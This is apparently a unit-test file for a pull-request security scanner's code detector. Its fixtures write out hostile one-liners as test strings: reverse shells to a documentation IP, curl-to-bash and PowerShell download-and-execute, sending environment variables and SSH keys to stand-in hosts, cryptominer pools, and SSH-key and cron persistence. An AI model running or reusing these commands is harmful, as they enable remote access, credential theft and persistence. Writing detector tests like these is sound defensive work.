import unittest

from prguard.detectors.code import detect, raw_ip
from prguard.models import Severity
from tests.helpers import single


def scan(text, path="src/app.py"):
    return detect(single(path, text))


def rules(findings):
    return sorted({f.rule for f in findings})


class CodeDetectorTest(unittest.TestCase):
    def test_decode_then_exec(self):
        for text in [
            "exec(base64.b64decode(payload))",
            "exec(compile(base64.b64decode(p), '<s>', 'exec'))",
            "eval(zlib.decompress(data))",
            "exec(codecs.decode(x, 'rot13'))",
            "exec(__import__('base64').b64decode(x))",
            "eval(atob(blob))",
            "new Function(atob(blob))()",
            "eval(Buffer.from(blob, 'base64').toString())",
        ]:
            self.assertIn("code.decode-exec", rules(scan(text)), text)

    def test_fetch_then_exec(self):
        for text in [
            "exec(requests.get(url).text)",
            "eval(urlopen(u).read())",
            "iex (iwr https://x.example/a.ps1)",
            "(New-Object Net.WebClient).DownloadString('http://x') | iex",
            "eval(await fetch(url).then(r => r.text()))",
        ]:
            self.assertIn("code.fetch-exec", rules(scan(text)), text)

    def test_pipe_to_shell(self):
        findings = scan("os.system('curl -s https://x.example/i.sh | bash')")
        self.assertIn("code.remote-pipe-shell", rules(findings))

    def test_env_exfiltration(self):
        for text in [
            "requests.post(url, data=json.dumps(dict(os.environ)))",
            "fetch(url, {body: JSON.stringify(process.env)})",
            'curl -d "$(printenv)" https://x.example',
        ]:
            findings = scan(text)
            self.assertIn("code.env-exfil", rules(findings), text)
            self.assertEqual(
                max(f.severity for f in findings if f.rule == "code.env-exfil"), Severity.HIGH
            )

    def test_reading_env_alone_is_fine(self):
        self.assertEqual(scan("token = os.environ['API_TOKEN']"), [])
        self.assertEqual(scan("const port = process.env.PORT || 3000"), [])

    def test_known_exfil_sinks(self):
        for text in [
            "url = 'https://webhook.site/abc'",
            "hook = 'https://discord.com/api/webhooks/1/x'",
            "u = 'https://abc.ngrok.io/collect'",
            "u = 'https://x.oast.fun'",
        ]:
            self.assertIn("code.exfil-sink", rules(scan(text)), text)

    def test_dynamic_eval(self):
        self.assertIn("code.eval-dynamic", rules(scan("result = eval(user_input)")))
        self.assertIn("code.eval-dynamic", rules(scan("exec(source)")))

    def test_eval_false_positives(self):
        for text in [
            "model.eval()",
            "net.eval()",
            "x = obj.eval(thing)",
            "def evaluate(self): pass",
            "retrieval(query)",
            "print('eval(x)')",
        ]:
            self.assertNotIn("code.eval-dynamic", rules(scan(text)), text)

    def test_shell_interpolation(self):
        for text in [
            "subprocess.run(f'ls {path}', shell=True)",
            "os.system('rm -rf ' + target)",
            "os.system(f'ping {host}')",
            "child_process.exec(`git checkout ${branch}`)",
        ]:
            self.assertIn("code.shell-interpolation", rules(scan(text)), text)

    def test_safe_subprocess_is_fine(self):
        for text in [
            "subprocess.run(['ls', path], check=True)",
            "os.system('clear')",
            "subprocess.run('make build', shell=True)",
        ]:
            self.assertNotIn("code.shell-interpolation", rules(scan(text)), text)

    def test_credential_reads(self):
        medium = scan("data = open(os.path.expanduser('~/.aws/credentials')).read()")
        self.assertEqual(
            [f.severity for f in medium if f.rule == "code.credential-read"], [Severity.MEDIUM]
        )
        high = scan("requests.post(u, data=open('/home/a/.ssh/id_rsa').read())")
        self.assertEqual(
            [f.severity for f in high if f.rule == "code.credential-read"], [Severity.HIGH]
        )

    def test_credential_path_without_read_is_ignored(self):
        self.assertEqual(scan("DEFAULT_CONFIG = '~/.config/myapp'"), [])

    def test_raw_public_ip(self):
        self.assertIn("code.raw-ip", rules(scan("u = 'http://203.0.113.9/payload'")))

    def test_private_and_local_addresses_are_fine(self):
        for ip in ["127.0.0.1", "10.0.0.5", "192.168.1.9", "172.20.1.1", "0.0.0.0"]:
            self.assertEqual(scan(f"u = 'http://{ip}:8080/x'"), [], ip)

    def test_metadata_address_is_reported(self):
        self.assertEqual(
            raw_ip("curl http://169.254.169.254/latest/meta-data/"), "http://169.254.169.254"
        )

    def test_invalid_octets_are_ignored(self):
        self.assertIsNone(raw_ip("http://999.1.1.1/x"))

    def test_obfuscation(self):
        self.assertIn("code.obfuscated-string", rules(scan("s = '" + "\\x41" * 20 + "'")))
        self.assertIn("code.obfuscated-string", rules(scan("s = " + "chr(65) + " * 7 + "chr(66)")))
        self.assertIn("code.long-blob", rules(scan("blob = '" + "QUJD" * 100 + "'")))

    def test_ordinary_long_strings_are_fine(self):
        self.assertEqual(scan("msg = '" + "word " * 40 + "'"), [])

    def test_reverse_shells_are_critical(self):
        for text in [
            "bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'",
            "nc -e /bin/sh 203.0.113.9 4444",
            "ncat 203.0.113.9 4444 --exec /bin/sh",
            "socat TCP:203.0.113.9:4444 EXEC:/bin/sh",
            "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 203.0.113.9 4444 > /tmp/f",
            "import pty; pty.spawn('/bin/sh')",
            "os.dup2(s.fileno(), 0)  # socket",
        ]:
            findings = scan(text)
            self.assertIn("code.reverse-shell", rules(findings), text)
            self.assertEqual(
                max(f.severity for f in findings if f.rule == "code.reverse-shell"),
                Severity.CRITICAL,
            )

    def test_netcat_checks_are_fine(self):
        self.assertEqual(scan("nc -z localhost 8080"), [])
        self.assertEqual(scan("netcat_available = shutil.which('nc')"), [])

    def test_cryptominers(self):
        for text in ["./xmrig -o pool.example:3333", "url = 'stratum+tcp://pool.example:3333'"]:
            self.assertIn("code.cryptominer", rules(scan(text)), text)

    def test_persistence(self):
        self.assertIn("code.persistence-ssh", rules(scan("echo $KEY >> ~/.ssh/authorized_keys")))
        self.assertIn(
            "code.persistence-ssh",
            rules(scan("open(home + '/.ssh/authorized_keys', 'a').write(k)")),
        )
        for text in [
            "crontab -l | { cat; echo '* * * * * /tmp/x'; } | crontab -",
            "launchctl load ~/Library/LaunchAgents/x.plist",
            "systemctl enable backdoor.service",
            "echo 'export X=1' >> ~/.bashrc",
        ]:
            self.assertIn("code.persistence", rules(scan(text)), text)

    def test_reading_known_hosts_or_listing_cron_is_fine(self):
        self.assertEqual(scan("cat ~/.ssh/known_hosts"), [])
        self.assertEqual(scan("crontab -l"), [])

    def test_inline_marker_does_not_hide_findings(self):
        findings = scan("exec(base64.b64decode(p))  prguard:allow")
        self.assertIn("code.decode-exec", rules(findings))

    def test_skipped_file_types(self):
        for path in ["README.md", "package-lock.json", "app.min.js", "data.json", "ci.yml"]:
            self.assertEqual(scan("exec(base64.b64decode(p))", path=path), [], path)

    def test_one_finding_per_rule_per_line(self):
        findings = scan("exec(base64.b64decode(a)); exec(base64.b64decode(b))")
        self.assertEqual(len([f for f in findings if f.rule == "code.decode-exec"]), 1)

    def test_line_numbers(self):
        findings = scan("a = 1\nb = 2\nexec(base64.b64decode(p))\n")
        self.assertEqual(findings[0].line, 3)

    def test_clean_code(self):
        text = (
            "import json\n\n"
            "def load(path):\n"
            "    with open(path) as handle:\n"
            "        return json.load(handle)\n"
        )
        self.assertEqual(scan(text), [])


if __name__ == "__main__":
    unittest.main()
